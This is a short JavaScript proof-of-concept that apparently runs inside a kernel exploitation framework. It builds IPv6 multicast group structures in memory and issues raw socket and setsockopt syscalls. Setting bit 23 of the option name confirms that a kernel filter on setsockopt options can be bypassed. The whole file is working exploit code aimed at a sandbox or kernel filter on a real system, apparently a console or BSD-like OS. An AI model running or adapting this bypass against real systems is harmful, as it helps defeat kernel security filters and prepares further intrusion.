// Confirm the setsockopt sopt_name bit-23 filter bypass.
// Normal IPV6_JOIN_GROUP is swallowed (returns 0 without joining); with bit 23
// the real handler runs, so a non-multicast group (::1) must return EINVAL.
function poc_run() {
  const t = native_context.targets;
  const w32 = (a, v) => write32(a, v);
  const good = malloc(20);
  for (let i = 0; i < 20; i++) write8(good + i, 0);
  write32(good, 0x000002ff);      // ff02::
  write32(good + 12, 0x01000000); // ::1  -> ff02::1
  w32(good + 16, 1);              // ifindex 1 (lo0)
  const bad = malloc(20);
  for (let i = 0; i < 20; i++) write8(bad + i, 0);
  write32(bad + 12, 0x01000000);  // ::1 (not multicast)
  w32(bad + 16, 1);
  return [
    { rax: 0x61, address: t.syscall_wrapper, args: [28, 2, 0], tag: 'sock6' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 41, 12, good, 20], tag: 'join_normal' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 41, 0x80000c, bad, 20], tag: 'join_bypass_bad' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 41, 0x80000c, good, 20], tag: 'join_bypass_good' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 41, 0x80000d, good, 20], tag: 'leave_bypass' },
    { rax: 0x69, address: t.syscall_wrapper, args: [5, 41, 13, good, 20], tag: 'leave_normal' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
